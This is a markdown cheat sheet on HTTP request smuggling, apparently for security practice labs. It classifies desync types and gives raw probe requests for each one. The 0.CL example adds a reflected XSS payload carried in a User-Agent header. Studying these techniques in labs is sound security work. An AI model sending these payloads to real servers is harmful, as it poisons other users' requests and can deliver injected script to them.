# HTTP Request Smuggling

## Desync category

| Desync | front-end | back-end |
|---|---|---|
| CL.TE | `Content-Length` | `Transfer-Encoding` |
| TE.CL | `Transfer-Encoding` | `Content-Length` |
| H2.CL | HTTP/2 (intrinsic length) | injected `Content-Length` |
| H2.TE | HTTP/2 (intrinsic length) | injected `Transfer-Encoding` |
| CL.0 | `Content-Length` | ignores body (treats as 0) |
| 0.CL | ignores body (treats as 0) | `Content-Length` |

## Probe

1. Pick a POST / body-accepting endpoint → send to Repeater.
2. CL auto-update OFF. Group 2 tabs → "Send in sequence (single connection)":
   - A = probe
   - B = normal `GET /`
3. Desync confirmed if **B is anomalous** (404 / 4xx-5xx error / unexpected 200 / reflected prefix / hang / timeout). Run A per vector; stop when B breaks:

**CL.TE** — front-end covers whole body (CL); back-end stops at `0` chunk (TE), leftover `G` poisons B:
```
POST / HTTP/1.1
Host: LAB
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

**TE.CL** — front-end covers whole body (TE); back-end stops after 4 bytes `1e\r\n` (CL), leftover `GET /x…` poisons B:
```
POST / HTTP/1.1
Host: LAB
Content-Length: 4
Transfer-Encoding: chunked

1e
GET /x HTTP/1.1
Host: LAB

0

```

**H2.CL** — send as HTTP/2; inject `content-length: 0`; front-end covers whole body (H2); back-end stops right after the header line (CL), leftover `GET /x…` poisons B:
```
content-length: 0

GET /x HTTP/1.1
Host: LAB

```

**H2.TE** — send as HTTP/2; inject `transfer-encoding: chunked`; front-end covers whole body (H2); back-end stops at `0` chunk (TE), leftover `GET /x…` poisons B:
```
transfer-encoding: chunked

0

GET /x HTTP/1.1
Host: LAB

```

**CL.0** — POST to a body-ignoring endpoint (static / resources); front-end covers whole body (CL); back-end reads 0 (body unread), leftover `GET /x…` poisons B:
```
POST /resource HTTP/1.1
Host: LAB
Content-Length: 30

GET /x HTTP/1.1
Host: LAB

```

**0.CL** — front-end reads 0 so A ends at its headers; back-end uses A's `Content-Length` and swallows B's bytes as A's body. `X: Y` hides B's smuggled request line from the front-end (read as a header value); **A's CL ends exactly at `X: Y`**, so the back-end's next request starts at `GET /post…`:

Request A
```
POST /resources/images/blog.svg HTTP/1.1
Host: LAB
Content-Length: 56

```
Request B
```
GET /?x=1 HTTP/1.1
Host: LAB
Content-Length: 111
X: YGET /post?postId=2 HTTP/1.1
Host: LAB
User-Agent: "><script>alert()</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

x=y
```
